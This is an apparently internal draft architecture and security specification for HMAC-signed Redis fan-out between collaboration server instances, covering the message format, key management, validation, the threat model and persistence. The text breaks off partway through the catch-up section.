# Phase 5 — Signed Redis Fan-out: Architecture & Security Specification

> **DRAFT, revision 2 (2026-12-15), for owner review.** Sections 13–19 record what has been
> built on branch `phase-5-m2ab-fanout-core` since then. No migration or dependency was added.
>
> **Owner review of revision 1 (2026-12-15):**
> - **Approved:** D1, D3, D5, D6, D7, D9.
> - **Approved with conditions:** D2 (§4.3) and D4 (§6.3, provisional value).
> - **Changed:** D8. The revocation channel must be authenticated within Phase 5, before
>   multi-instance collaboration counts as production-ready. Revision 2 specifies this in §12
>   and adds it to the plan as milestone **M2r**.
>
> **Owner approval of revision 2 (2026-12-15):**
> - the revised M2 plan and the order M2a → M2b → M2r → M2c → M2d;
> - D8a–D8d with additional conditions (§11.3) and D10;
> - implementation of **M2a and M2b only**.
>
> **Implementation status (2026-12-15):** M2a and M2b are implemented on branch
> `phase-5-m2ab-fanout-core` (not pushed, not merged) and approved by the owner (§13). M2r was
> approved and finalised (§14). M2c is implemented as a separate commit on the same branch (§15).
> One change to an approved rule needs the owner's approval: held parts (§4.3, §15.3).
>
> **Approved direction (owner, 2026-12-14):** Option B, a first-party Redis fan-out extension with
> authenticated messages. `@hocuspocus/extension-redis` will not be added. Evidence:
> `docs/PHASE_5_M1_FINDINGS_DRAFT.md`.
>
> Prepared 2026-12-15 on `main` at `eae9fbc`. Hocuspocus server **4.10.0** as installed.
> Line references are to `@hocuspocus/server/dist/hocuspocus-server.esm.js` 4.10.0.

Labels: **[Approved]** decided by the owner or existing docs. **[Proposed]** awaiting approval.
**[Verified]** checked against the installed code or measured in the M1 spike.

---

## 1. Scope and principles

**Goal:** two or more collab instances serve the same document. Every edit, every presence
change and every recovery is equivalent to a single instance, and no new path lets content,
identity or a write in without the checks a client connection gets.

**Principles:**
1. **A Redis message is untrusted input until it is authenticated.** Even once authenticated, it
   can only do what an honest peer instance could do.
2. **Peers relay only what they validated.** Receivers still re-check content (defence in depth,
   §4.3).
3. **Nothing from Redis creates, loads, unloads, deletes or authorizes anything.** A message only
   affects a document already open on the receiving instance.
4. **Every instance stores what it holds.** Acknowledgements stay per instance and are based only
   on its own commits.
5. **A failure on the bus degrades to "live updates from other instances are delayed".** It never
   leads to lost data, a crash, or a disconnection of all users.

**Out of scope for M2:**
- cross-instance presence ownership (M3);
- the outage notice to clients (M4);
- load targets (M5);
- browsers (M7);
- several **backend** instances (Phase 11);
- ~~signing the revocation channel~~: now **in scope** as M2r (§12, decision D8, changed by the owner).

---

## 2. Message protocol

### 2.1 Channels

| Channel | Carries |
|---|---|
| `syncspace:collab:fanout:v1:<room>` | Document messages. `<room>` is the room name, `ws:<workspaceUuid>:doc:<documentUuid>` (`apps/collab/src/rooms.ts`) |
| `syncspace:collab:fanout:v1:_control` | Instance messages: heartbeat, instance leaving |

An instance subscribes to a document channel only while the document is open locally (exact
`SUBSCRIBE`, never a pattern). It subscribes to the control channel for its whole lifetime.

### 2.2 Envelope (binary, big-endian)

| Offset | Size | Field | Rules |
|---|---|---|---|
| 0 | 4 | `magic` | ASCII `SSFO`; otherwise discard |
| 4 | 1 | `version` | `1`; any other value is refused as `unsupported-version` |
| 5 | 1 | `type` | §2.3; unknown is refused as `unsupported-type` |
| 6 | 2 | `flags` | must be `0` in v1; otherwise `malformed` |
| 8 | 8 | `keyId` | identifies the signing key (§3.2); unknown is refused as `unknown-key` |
| 16 | 16 | `senderId` | random 128-bit instance id, new at every process start |
| 32 | 8 | `seq` | message id within the sender: starts at 1, +1 per published message, across all channels |
| 40 | 8 | `sentAt` | sender clock, Unix ms |
| 48 | 2 | `roomLen` | 1–128 on document channels; 0 on the control channel |
| 50 | `roomLen` | `room` | UTF-8; must parse with `parseRoomName` and equal the channel's room |
| … | 4 | `payloadLen` | at most the type's limit (§2.4) |
| … | `payloadLen` | `payload` | type-specific (§2.3) |
| end−32 | 32 | `mac` | HMAC-SHA256 (§2.5) |

- **Message id** = (`senderId`, `seq`): globally unique, and the basis of replay protection.
- **Envelope overhead:** 86 bytes + `room` (about 128 bytes in total).

### 2.3 Message types and payloads

| Type | Name | Channel | Payload | Receiver action |
|---|---|---|---|---|
| 1 | `UPDATE` | document | Yjs update (v1 encoding): the merged updates of one event-loop turn that the sender accepted from its own clients | Validate (§4.3), then apply with origin `FANOUT_REMOTE` |
| 2 | `SYNC_REQUEST` | document | `u32` length + state vector (canonical encoding) | Reply `SYNC_REPLY` to the sender |
| 3 | `SYNC_REPLY` | document | `target` (16 bytes), `u32` length + diff (non-empty), `u32` length + responder state vector (canonical; may be empty) | Only if `target` = own id: validate and apply the diff; then, if the responder lacks something, send it an `SYNC_REPLY` diff (`responderStateVector` is empty in that answer, so the exchange ends) |
| 4 | `AWARENESS` | document | y-protocols awareness update containing **only client ids owned by the sender's own connections** | Awareness checks (§4.4), then apply with origin `{source:'redis'}` |
| 5 | `AWARENESS_QUERY` | document | empty | Reply `AWARENESS` with this instance's own connections' states only |
| 16 | `HEARTBEAT` | control | `u8` count (1–3), then that many 8-byte key ids this sender accepts | Liveness of peers; key-mismatch detection (§3.5) |
| 17 | `INSTANCE_LEAVING` | control | empty | Remove the sender's awareness states from every open document (M3) |

- No relayed save confirmations, access messages or stateless messages: those stay per
  connection and per instance (§6.2).
- Types 6–15 and 18–255 are refused as `unsupported-type`.

### 2.4 Size limits [Approved with D1/D5 as defaults; adjustable]

| Item | Limit | Source |
|---|---|---|
| `UPDATE` payload | `COLLAB_MAX_UPDATE_BYTES` (1 MiB). A turn's merged updates above it are published as several messages, one per original update | same limit as a client update |
| `SYNC_REPLY` diff | `COLLAB_MAX_DOCUMENT_BYTES` (5 MiB) | a whole document at most |
| State vector | 64 KiB | far above real documents (≈10 bytes per client id) |
| `AWARENESS` | 64 KiB | the existing per-connection client limit makes this generous |
| Whole envelope | 5 MiB + 128 KiB | checked **first**, before any parsing or hashing |

Redis's default pub/sub output-buffer limit (`client-output-buffer-limit pubsub 32mb 8mb 60`) can
disconnect a slow subscriber. The reconnect protocol (§6.5) recovers from that. Large diffs are
rare (catch-up only).

### 2.5 Authentication

```
mac = HMAC-SHA256(macKey, "SSFO/v1\0" ‖ channelName ‖ 0x00 ‖ envelope[0 .. end−32])
```

- The channel name is bound into the MAC, so a valid message can't be moved to another
  document's channel. The room inside the envelope must also equal the channel's room.
- Verification recomputes the MAC with the key named by `keyId` and compares with
  `crypto.timingSafeEqual` (constant time, equal lengths guaranteed by the fixed 32-byte field).
- **No truncation.** Node's built-in `crypto` only: no dependency.

### 2.6 Scheme choice [Approved — D1, 2026-12-15]

| Scheme | Gives | Costs | Verdict |
|---|---|---|---|
| **HMAC-SHA256, shared key** | Integrity and authenticity ("sent by a key holder"); fast (~1 µs per KB); built into Node; simple rotation | Any key holder can claim any `senderId`; no confidentiality | **Recommended** |
| Ed25519, one key pair per instance | Proves *which* instance sent it; one instance can be revoked | Public-key distribution and allowlist; ~10× verify cost. Little gain, because a compromised instance already has database write access (§5.4) | Not now; revisit if instances span trust zones |
| AES-256-GCM / ChaCha20-Poly1305 (AEAD) | Also hides content from Redis and its operators | Nonce discipline (random 96-bit nonces need rotation well before 2³² messages per key); more code. Content is already plaintext in Postgres; network confidentiality comes from Redis TLS | Optional later (D9); not in M2 |
| Redis ACL/AUTH alone | Limits who can connect | Anything with publish rights can still inject (proven in M1) | Necessary hygiene, not sufficient |

### 2.7 Receive pipeline (normative order)

Each step is cheap, and the expensive steps come after the cheap rejections. The listener is a
**synchronous** function: everything runs inside one `try/catch`, and any asynchronous
continuation it starts ends in `.catch()`. **No path can produce an unhandled rejection or an
uncaught exception.**

1. **Size:** larger than the envelope limit → drop (`oversize`).
2. **Fixed header:** bounds-checked read; magic, version, flags and type range → `malformed` /
   `unsupported-version` / `unsupported-type`. Length fields must add up to the message size
   exactly (`malformed`). The payload must be within its type's limit (`oversize`). This is
   checked here, so no MAC is computed over an oversized payload.
3. **Key:** `keyId` must be in the keyring → otherwise `unknown-key`, plus mismatch accounting
   (§3.5).
4. **MAC:** verified → otherwise `bad-mac`.
5. **Own message:** `senderId` = own id → ignore silently.
6. **Freshness:** `|now − sentAt| ≤ COLLAB_FANOUT_MAX_SKEW_MS` (30 s) → otherwise `stale`.
7. **Replay:** `seq` must be greater than the last `seq` accepted from this `senderId` → otherwise
   `replay`. Redis delivers one publisher connection's messages in order, so honest traffic is
   strictly increasing; gaps are normal (channels not subscribed). Sender state expires after
   10 minutes of silence, and never sooner than 2 × skew + 1 s, so anything it sent before is
   already refused as `stale`. At most 1 024 senders are tracked; while all are recent, a new
   sender is refused (`too-many-senders`).
8. **Room:** parses, and equals the channel's room → otherwise `wrong-room`. If the document isn't
   open here, ignore it (never load). If the document is loading, buffer the message (§6.5).
9. **Payload:** type-specific decoding with the limits in §2.4 → otherwise `malformed`.
10. **Semantic checks:** content validation (§4.3) or awareness checks (§4.4) → otherwise
    `invalid-content` / `invalid-awareness`.
11. **Apply:** in a Yjs transaction or an awareness update with the fan-out origin; failures are
    caught → `apply-failed`.

**Logging and metrics.** Every refusal increments `fanout_rejected_total{reason}`. It is logged
rate-limited (at most 1 line per reason per sender per minute), with sender id, key id, type,
room id and sizes. Payloads, MACs and key material are never logged.

### 2.8 Publish rules

- **One publisher connection per instance.** All messages go through it, so `seq` order equals
  delivery order.
- `UPDATE` messages are only produced in `onChange` for transactions whose origin is **not**
  `FANOUT_REMOTE`. That covers connection writes (already validated by access control) and server
  writes. Persistence's `LOADED` origin never reaches `onChange`; that is the existing
  Persistence design.
- A turn's updates are merged with `Y.mergeUpdates` and published in `setImmediate`. Above
  1 MiB, they are sent one by one.
- A publish failure (Redis down) is caught and counted. Nothing is queued without bound: the
  ioredis offline queue is disabled (`enableOfflineQueue: false`) on the publisher, and recovery
  relies on the catch-up protocol (§6.5), not on replaying a queue.
- The extension **does not implement `beforeBroadcastStateless`**. Hocuspocus calls that hook
  without awaiting or catching it (line 1658), and that was the M1 crash. A static test enforces
  this (§7.3).

---

## 3. Secret management [Approved — D5 and D6, 2026-12-15]

### 3.1 Configuration

| Variable | Meaning | Default |
|---|---|---|
| `COLLAB_FANOUT` | `off` / `on` | `off` (production enables it once instance count > 1, Phase 11) |
| `COLLAB_FANOUT_SECRET` | the **active** key: signs, and is accepted | none; required when `on` |
| `COLLAB_FANOUT_SECRETS_ACCEPTED` | up to 2 additional keys, comma-separated, **accepted only** (rotation) | empty |
| `COLLAB_FANOUT_REDIS_URL` | Redis for fan-out | `REDIS_URL` |
| `COLLAB_FANOUT_MAX_SKEW_MS` | freshness window | `30000` |
| `COLLAB_FANOUT_INITIAL_SYNC_MS` | wait for peers when a document opens | `1000` |
| `COLLAB_FANOUT_REMOTE_STORE_DELAY_MS` | store delay for changes received only from peers (§6.3) | `2000` |
| `COLLAB_FANOUT_ANTI_ENTROPY_MS` | periodic state-vector check per open document | `60000` |
| `COLLAB_INSTANCE_NAME` | human label for logs and metrics only (not trusted, not in MACs) | host name |

**Secret format:** base64 or base64url of **at least 32 random bytes** (256 bits). Generate with
`openssl rand -base64 32`. It comes from the deployment's secret store (environment injection),
like `COLLAB_SERVICE_TOKEN`. It is never committed, never in images, never on a command line.

### 3.2 Key derivation and ids

```
macKey = HKDF-SHA256(ikm = decoded secret, salt = "syncspace/collab-fanout", info = "v1/hmac", L = 32)
keyId  = first 8 bytes of SHA-256("syncspace/collab-fanout/v1/key-id" ‖ macKey)
```

- HKDF separates this use from any other use of the same bytes.
- `keyId` lets receivers choose the key without trial verification.
- The key id is a one-way fingerprint and safe to log. It is the **only** key-related value ever
  logged.

### 3.3 Startup validation (fail fast: the process exits before listening)

With `COLLAB_FANOUT=on`, the process refuses to start when:
- the secret is missing;
- it doesn't decode as base64/base64url;
- it decodes to fewer than 32 bytes;
- all its bytes are identical;
- it equals `COLLAB_SERVICE_TOKEN` (or its decoded bytes);
- any accepted key is invalid by the same rules;
- there are more than 2 accepted keys;
- any key is repeated;
- `NODE_ENV=production` and the secret is the development value.

Error messages name the variable and the rule, **never the value**. The config schema's refusal
messages are custom; zod's prettified errors don't echo string values for these checks, and a
test asserts it.

In development and test only, a fixed development secret is allowed (same pattern as
`DEV_SERVICE_TOKEN`).

### 3.4 Rotation without disconnecting everyone

The procedure uses rolling restarts, one instance at a time. A restart moves only that
instance's users, who reconnect to another instance and resend anything unacknowledged
(existing client behaviour).

| Step | Every instance, after its restart | Invariant |
|---|---|---|
| 1 | active = OLD, accepted = NEW | every running instance accepts OLD (all sign with it) |
| 2 | active = NEW, accepted = OLD | every running instance accepts both; instances sign with either |
| 3 | active = NEW, accepted = (none) | only after step 2 finished everywhere; nobody signs OLD any more |

At every moment, each running instance accepts every key any other running instance signs with,
so live collaboration never splits. Emergency rotation after a leak is possible: run steps 2 and
3 back to back, accepting a short window of split live views (see §3.5), with no data loss.
[Optional later] reload keys on `SIGHUP` instead of restarting.

### 3.5 Mismatched secrets

**Detection:**
- `unknown-key` refusals are counted per (sender, key id).
- Each instance publishes a `HEARTBEAT` every 5 s, signed with its active key and listing the key
  ids it accepts.
- An instance that sees a peer's heartbeat with an unknown key logs, once per minute per peer, an
  error like `fan-out key mismatch: instance <senderId> (<name?>) signs with key <keyId>, not
  accepted here (accepting <ids>)`. The heartbeat itself fails verification, so only the key id
  and sender id from its header are used; both are unauthenticated and only logged.
- `/health` reports `fanout: "key-mismatch"`: degraded, not failing. Load balancers must not kill
  instances for it. A metric `fanout_key_mismatch` is set.

**Effect:**
- Instances in different key groups stop seeing each other's live edits and presence.
- Each instance still validates and **stores** everything it receives from its clients, so
  nothing is lost. Users on different groups see each other's edits after a reload, or once the
  keys match again (anti-entropy, §6.5, merges everything).
- No user is disconnected. M4's "live updates from others are delayed" notice covers this state,
  as it covers a Redis outage.
- The choice is "degraded, not fail-closed" (decision D6).

### 3.6 Never exposed

- The secret, the decoded bytes, `macKey` and MAC values are never logged, put in metrics, error
  messages, health output, crash reports or `/metrics`. Neither is message payload content.
- **Test:** capture all log output across startup, a refusal of each kind, a key mismatch and a
  rotation, and assert it contains none of: the secret, its decoded bytes in hex or base64, or
  `macKey` in hex or base64.

---

## 4. Security and authorization

### 4.1 Trust boundary

```
 trusted ─────────────────────────────────────────────────────────────┐
 │ collab instances (hold the fan-out key + DB role syncspace_collab)  │
 │ backend (authorizes; publishes revocations)   Postgres              │
 └─────────────────────────────────────────────────────────────────────┘
 untrusted: browsers / clients; anything else that can reach Redis;
            Redis itself as a message carrier (it can drop, delay,
            duplicate, reorder, replay — it cannot forge without the key)
```

### 4.2 Validation before a message can affect a document

| Guarantee | Mechanism | Verified by (M2 tests) |
|---|---|---|
| Unsigned or forged messages rejected | MAC over channel + envelope; keyring lookup; constant-time compare | forged/tampered/wrong-key/wrong-channel tests (M1 shows the attack on upstream) |
| Invalid updates can't bypass the content validator | Peers publish only validated content (§2.8), **and** receivers re-validate (§4.3) | key-holding attacker publishes a schema-invalid update → refused, not applied, not stored |
| Presence identities can't be spoofed | Only signed messages; senders publish only their own connections' states, already stamped; receivers check the stamp's shape and ownership (§4.4) | forged awareness refused; signed awareness for a client id owned locally refused |
| Old messages can't be replayed | ±30 s freshness + per-sender strictly increasing `seq` | replay within 30 s refused (`replay`); after 30 s refused (`stale`) |
| Malformed messages can't crash the process | size first, bounds-checked parsing, one `try/catch`, synchronous listener, no `beforeBroadcastStateless` | fuzz test (≥100k random and mutated envelopes) with an `unhandledRejection`/`uncaughtException` tripwire |
| No bypass of persistence or authorization | §4.5 | §8.2 |

### 4.3 Content re-validation on receipt [Approved with conditions — D2, 2026-12-15]

The plan draft rejected re-validating remote updates (`unknown-parent` on out-of-order
delivery). The owner approved doing it, with deferral, under the conditions in §4.3.1.

- Each `UPDATE` / `SYNC_REPLY` diff runs through the existing `validateUpdate(doc, update, model)`
  before it is applied.
- `ok` → apply.
- `ok + held` → **defer, like `unknown-parent`** *(changed in M2c after the independent review,
  §15.3; owner approval pending)*. Revision 2 said: "apply; a `held` part stays pending inside
  Yjs, as for clients". The review showed that a held part's content is never checked and that
  Yjs sends pending structs to every browser and peer that syncs. So no server document keeps
  pending structs or pending deletions any more, whether they come from a client or a peer
  (`HeldContentGuard`). A remote update that deletes clocks not yet here waits too.
- `unknown-parent` → **defer, don't refuse**. Updates from *different* senders aren't ordered, so
  a reference to a peer's item can arrive first. The update joins a per-document deferral queue
  (at most 256 updates / 8 MiB / 10 s). It is re-validated after every applied remote update.
  - On expiry, the instance sends `SYNC_REQUEST` to all peers and drops the queue; the diff
    replies bring the same content, complete.
  - The queue overflowing has the same effect.
- `malformed` → **drop and catch up, never quarantine** *(changed in M2c, §15.3)*: some
  structural verdicts depend on what the receiver holds (for example, an overlap with an item it
  has garbage-collected), so they don't prove malice.
- Any other refusal (`unknown-node`, `invalid-mark`, …) is a **security event**:
  - the message is dropped and logged at error level with sender id, key id and rejection
    category;
  - `fanout_invalid_content_total` is incremented;
  - the sender id is **quarantined**: all further messages from it are dropped for 5 minutes
    (until M2c's review: until it restarts), and an alert is raised. The time limit exists because
    sender ids are not secret: a key holder can get an honest instance quarantined.

  An honest peer never sends such content; it validated it already.
- **Determinism rule:** a receiver may only refuse remote content for reasons that depend on the
  update and the items it references, never on per-instance state such as the size counter.
  Otherwise instances would diverge permanently. That is why the document size limit is **not**
  applied to remote updates (they are counted, not refused). The size limit stays enforced where
  a client writes.
- **Cost:** validation runs once more per receiving instance. M5 measures it.
- **Benefit:** a leaked fan-out key alone can't inject content the editor rules forbid (scripts,
  unknown nodes, unsafe link values). It can only inject rule-conforming vandalism, which is the
  same thing an authorized editor could write.

#### 4.3.1 Owner conditions and how each is met

| Condition | How it is met | Proved by (M2c) |
|---|---|---|
| Validate remote updates before they affect document state | `validateUpdate` runs before `Y.applyUpdate`. A deferred update is held as bytes outside the Y.Doc: it isn't applied, so Yjs doesn't keep it as pending either | V1, V6 |
| Buffer unresolved `unknown-parent` updates with strict size and time limits | Limits in §4.3.2, all enforced before an update is queued | V4 |
| Request catch-up when necessary | On expiry or overflow: drop the queued updates, send `SYNC_REQUEST` (at most 1 per document per 2 s). The diff replies are validated like any update | V2, V4 |
| Never apply, persist or broadcast invalid updates | Refused and deferred updates never reach the Y.Doc. That means no `update` event, so Persistence never queues them and Hocuspocus never relays them (H3). Receivers never republish remote content (§2.8) | V6 |
| Test out-of-order, concurrent and duplicated updates | V1–V3 | V1–V3 |
| Validation can't be exploited for memory or CPU exhaustion | §4.3.2 | V4, V5 |

#### 4.3.2 Resource limits (defaults: configurable, measured in M2c and M5)

**Who can reach the validator.** Only messages that passed the MAC, freshness and replay checks.
An unauthenticated flood costs at most one HMAC over at most 5 MiB per message (§2.7), and
Redis ACLs limit who can publish at all (D9).

**Memory: deferral queue.**

| Limit | Default | When exceeded |
|---|---|---|
| Entries per document | 256 | drop the document's queue, `SYNC_REQUEST` |
| Bytes per document | 8 MiB | same |
| Bytes per sender, all documents | 16 MiB | drop that sender's newest message (counted as `deferral-overflow`) |
| Bytes, whole instance | 64 MiB | drop the oldest document queue, `SYNC_REQUEST` for that document |
| Age of an entry | 10 s | drop it, `SYNC_REQUEST` |

Entries of a quarantined sender are removed. Duplicate entries (same sender and `seq`, or the same
bytes) are stored once.

**CPU: re-validation.**
- The deferral queue is re-checked at most once per event-loop turn per document (coalesced), and
  only after a remote update was actually applied there.
- A re-check pass stops after a budget of **20 ms**. The rest waits for the next pass.
- Every validation's duration is measured (`fanout_validate_ms` histogram). A document whose passes
  run over the budget for 5 s in a row drops its queue and falls back to `SYNC_REQUEST`.

**CPU: catch-up amplification.**
- `SYNC_REPLY` is sent at most once per (requester, document) per second.
- A diff computed for one state vector is reused for identical requests in the same turn.
- Anti-entropy runs at most every 60 s per document.

**Event-loop lag.** Monitored (`eventloop_lag_ms`). M2c's flood test (V5) sets the acceptance
threshold.

**What a key holder can still do.** Spend this instance's bounded budgets. That causes degraded
live sharing, never lost data or a crash. The instance's memory stays within the caps above. The
behaviour is the same as for any authenticated peer, and the sender is quarantined as soon as it
sends anything a rule refuses.

#### 4.3.3 Tests for D2 (M2c)

| # | Test |
|---|---|
| V1 | **Out of order:** three instances. B's update references A's item, and the bus delivers B's update to C first → deferred, then applied once A's arrives. The final state equals a single-instance replay. No client sees an error |
| V2 | **Concurrent:** 3 instances × 2 clients edit one paragraph at once. Seeded random delivery order with up to 200 ms delays, 50 seeds → all converge. DB state on reload = live state. Deferral expiries are counted and recovered by catch-up |
| V3 | **Duplicated:** every message delivered 2–3× (test bus) → same final state, 0 extra rows, 0 extra relays to clients |
| V4 | **Exhaustion, memory:** a key-holding attacker floods `unknown-parent` updates (references to items that never exist) at 50 MiB/s for 30 s → deferral memory never exceeds its caps. `SYNC_REQUEST` ≤ 1 per document per 2 s. Honest editing on the same documents still converges |
| V5 | **Exhaustion, CPU:** worst-case 1 MiB updates (deep nesting, many marks) and 5 MiB diffs → the validation time is recorded. Re-check passes keep within the 20 ms budget, and event-loop lag p99 stays under the threshold set from this test's baseline (proposal: 100 ms) |
| V6 | **Invalid never lands:** a schema-invalid signed update → not in the Y.Doc, 0 rows, not received by any local client, not re-published, sender quarantined. Repeat with the invalid update sitting in the deferral queue when its parent arrives → refused then, same outcome |

### 4.4 Presence (awareness)

- Senders publish only states of client ids owned by their own connections. Presence stamps those
  with the verified `user.id`. Relayed and remote states are never republished, which avoids
  echo.
- Receivers drop entries without a well-formed stamped `user.id` (UUID), and states above the
  size limit.
- Receivers keep the **first owner** of a client id: a remote update for a client id owned by a
  local connection is dropped. Cross-instance ownership bookkeeping (owner = local connection or
  `senderId`) and removal on `INSTANCE_LEAVING` / heartbeat loss (15 s) are M3 work, specified here
  so M2's wire format already carries them.
- **Residual risk:** an authenticated peer is trusted to have stamped correctly. A compromised
  instance can show any user as present. This is the same trust as content (§5.4).

### 4.5 What messages can never do

- Load, create, initialize, unload or delete a document.
- Call the backend's authorize channel.
- Create or modify a connection, its access level, its read-only state or its session.
- Send a save confirmation to any client. Confirmations are always the receiving instance's own
  commit (§6.2).
- Write to Postgres directly. Remote content reaches the database only through Persistence,
  after validation, like any other change.
- Affect revocation. That is a separate channel, and fan-out never feeds it.
- Exceed size limits on the wire (§2.4).

---

## 5. Threat model

### 5.1 Assets

- Document content (integrity, confidentiality).
- Presence identity.
- Availability of collaboration.
- Durability ("acknowledged is never lost").
- The fan-out key.

### 5.2 Threats and controls

| # | Threat (STRIDE) | Attacker | Control | Residual |
|---|---|---|---|---|
| T1 | Spoofing: forge content or presence on Redis | anything that can publish | HMAC, keyring, channel binding | none without the key |
| T2 | Tampering: modify messages in flight | network or Redis | HMAC | none |
| T3 | Replay: old updates or presence | network or Redis | freshness + `seq` | updates are idempotent anyway; a first-seen sender's message within 30 s is accepted (harmless: an idempotent update, or presence ≤30 s old) |
| T4 | DoS: oversized or garbage floods | anything that can publish | size-first drop, cheap rejection order, rate-limited logs | CPU spent on MACs of floods; Redis ACL limits who can publish |
| T5 | DoS: crash via malformed input | anything that can publish | containment (§2.7), fuzzing | none known |
| T6 | Information disclosure: read content on Redis | Redis operator, network | Redis TLS and private network (Phase 11); AEAD optional (D9) | content readable by the Redis operator, as by the DB operator |
| T7 | Elevation: key leak (config, logs, CI) | outsider with the key | rule-based re-validation (D2), quarantine, rotation (§3.4), no secret in logs | rule-conforming vandalism and presence spoofing until rotated |
| T8 | Compromised collab instance | attacker on an instance | §5.4 | full content compromise |
| T9 | Split brain from key mismatch | operator error | detection + degraded mode (§3.5) | live views diverge until fixed; no data loss |
| T10 | Revocation channel forgery or replay (existing Phase 4 gap) | anything that can publish, or Redis/network | Ed25519-signed messages, `seq`, freshness, hole detection (§12) | a backend compromise (the authority itself) |

### 5.3 Abuse of honest behaviour

- Redis can reorder messages between senders: handled by deferral (§4.3).
- Redis can drop messages (slow-subscriber disconnects): handled by reconnect catch-up and
  anti-entropy (§6.5).
- Redis can delay messages past 30 s: they are refused as `stale`, then recovered by
  anti-entropy.

### 5.4 If a legitimate instance is compromised

A collab instance holds three things:
- the fan-out key;
- database credentials for role `syncspace_collab`, which writes `document_updates` and
  `document_snapshots` for any document;
- the bearer tokens of users connected to it.

An attacker there can therefore:
- write arbitrary content into stored documents directly in Postgres, which is loaded unvalidated
  as `LOADED` on the next open;
- publish signed fan-out messages: schema-invalid content is refused by peers (D2) and gets the
  instance quarantined; rule-conforming content and presence spoofing propagate;
- act as connected users towards the backend until their tokens expire.

**Instance compromise therefore equals database-write compromise.** No fan-out design changes
that. Separate keys per instance (Ed25519) wouldn't either, because of the direct database
access.

**Controls:**
- least-privilege role (exists);
- network isolation (Phase 11);
- quarantine and alerting on invalid content;
- the response runbook: rotate the fan-out key (§3.4), the DB password and the service token;
  revoke sessions; restore from backup or from compaction history if content was altered.

### 5.5 The revocation channel (now in scope: §12)

Revision 1 proposed deferring this. The owner changed D8: the revocation channel is
authenticated in Phase 5 (milestone M2r), and multi-instance collaboration is not
production-ready without it. §12 holds the design.

---

## 6. Persistence and recovery

### 6.1 Every instance stores what it holds [Approved; delay value provisional — D4]

**Remote content is applied with:**

```ts
FANOUT_REMOTE = { source: 'local', skipStoreHooks: true, context: { fanout: true } }
```

**[Verified] Hocuspocus 4.10.0 behaviour with that origin:**
- it runs `onChange`, and our extension recognises the origin by identity and doesn't republish;
- it skips the immediate store scheduling (`shouldSkipStoreHooks`, lines 61–67);
- it still relays the update to local connections (`Document.handleUpdate`, line 764);
- Persistence's update listener queues it (`extension.ts:159`).

The fan-out extension then schedules the store itself: `instance.storeDocumentHooks(document,
payload)` after `COLLAB_FANOUT_REMOTE_STORE_DELAY_MS` (2 s). A store triggered earlier by a local
change flushes the remote updates with it, because Persistence flushes its whole queue.

**Change from the spike:** the prototype used `skipStoreHooks: false`, so remote changes were
stored with the local debounce. The delay separates "store my clients' edits fast" from "store
peers' edits soon, mainly as a backstop".

### 6.2 Save confirmations (unchanged semantics)

- A client sees "Saved" only from the instance it is connected to. That instance sends the
  `persisted` snapshot after its own commit (unchanged `Persistence.flush`), and the `durable`
  state on connect (unchanged).
- Confirmations are not relayed between instances. `persisted` goes through Hocuspocus's local
  `broadcastStateless`, and we don't implement the cross-instance hook.
- A client that moves to another instance is acknowledged once that instance has committed state
  covering the client's updates:
  - either it already held them (fan-out) and stored them within the remote delay;
  - or the client resends them (existing behaviour) and they are stored as local changes.

  M1 verified both paths.

### 6.3 Duplicates and write amplification

**Duplicates on the wire:**
- `seq` refuses replays.
- Yjs ignores structs it already has: no `update` event, so no queue entry and no row.
- **Test:** replaying 2× the captured traffic adds 0 rows.

**The same change stored by several instances:**
- up to one row per instance holding the document;
- loading merges rows idempotently;
- compaction (500 rows / 1 MiB) folds them into the snapshot.

**Controls:**
1. a remote store delay of 2 s against a local debounce of 0.5 s (at most 2 s);
2. an anti-entropy round adds a row only when something was actually missing;
3. compaction thresholds stay per instance; the exclusive advisory lock serialises them
   **[Verified safe in M1]**.

**D4 status: approved provisionally (2026-12-15).** 2 s is the **initial implementation value,
not a production setting**.
- It is a configuration value (`COLLAB_FANOUT_REMOTE_STORE_DELAY_MS`, allowed range 0–30 000 ms),
  so it can change without a code change.
- M2c's tests run with several values (0, 2 000 and 10 000) so that no behaviour depends on 2 s.
- M5 recommends the production value from these measurements, at production debounce settings,
  with 1, 2 and 3 instances:

| M5 measures | How |
|---|---|
| Database write amplification | rows and bytes per accepted edit, per instance count, against single-instance |
| Save latency | edit → "Saved" on the editing client (p50/p95/p99); edit → committed on **every** instance holding the document |
| Memory usage | queued remote updates per document and per instance; process RSS over a 30-min run |
| Compaction behaviour | compactions per document per hour, duration, advisory-lock waits, and conflicts between instances compacting the same document |
| Recovery after instance crashes | `SIGKILL` at random points of the store cycle (before, during and after COMMIT, inside the remote delay): every acknowledged update is in the database; time until the surviving instance has stored it |

Each value is tried (for example 0, 0.5, 2, 5 and 10 s). The owner chooses the production value
from the trade-off table M5 produces. Acceptance thresholds are set then (proposal: rows ≤ 2×
single-instance at 2 instances; nothing acknowledged ever lost at any value).

**Deferred optimisation (D4), only if M5 shows a need: "peer-commit coverage".**
- Peers announce a signed commit summary: snapshot + state vector, the `persisted` payload.
- A receiver drops queued remote updates that a peer's commit covers.
- Cost: merging delete sets across peers, more code.

### 6.4 Instance crash before persisting

| Situation | Outcome |
|---|---|
| A received a client edit, relayed it, crashed before committing; B holds it | B stores it within the remote delay. The client reconnects to B and gets the `durable` state, or resends (a no-op on B) and B's next commit acknowledges it. **[Verified in M1 with the spike's equivalent]** |
| A crashed before relaying | Only the client has it. The client resends to B on reconnect, and B stores it as a local change (existing Phase 4 guarantee) |
| A and B both crash within the remote delay | The client still holds every unacknowledged update and resends (Phase 4 M6 behaviour; lost only if the tab also closes, which is the Phase 6 offline limitation) |

The remote delay widens the window in the last row. It is the trade-off for less write
amplification, which is why it stays small (2 s) and configurable.

### 6.5 Catch-up

**Opening a document:**

1. `onLoadDocument` (priority 1000, before Persistence at 500): mark the room *loading*, then
   `SUBSCRIBE` (await the ack) **before** the database read.
2. Messages for a loading room are **buffered**, at most 1,000 messages / 16 MiB; overflow drops
   the buffer, and step 3 covers it.

   **[Verified]** Changes applied during `onLoadDocument` don't reach `onChange` (it is attached
   after load, line 1625), and Persistence's listener isn't registered yet, so they wouldn't be
   stored.
3. `afterLoadDocument`:
   - apply the buffer (through validation);
   - if `PUBSUB NUMSUB` > 1, send `SYNC_REQUEST(own state vector)` and wait for the first
     `SYNC_REPLY` addressed to us, or `COLLAB_FANOUT_INITIAL_SYNC_MS`;
   - answer what responders lack (two-way delta).
4. **[Verified]** Connections attach only after `afterLoadDocument` resolves (lines 928–929), so
   the first client sync already includes peers' unsaved state.

**Redis reconnect** (subscriber `ready` after a loss):
1. re-`SUBSCRIBE` every open room and await the acks (barrier);
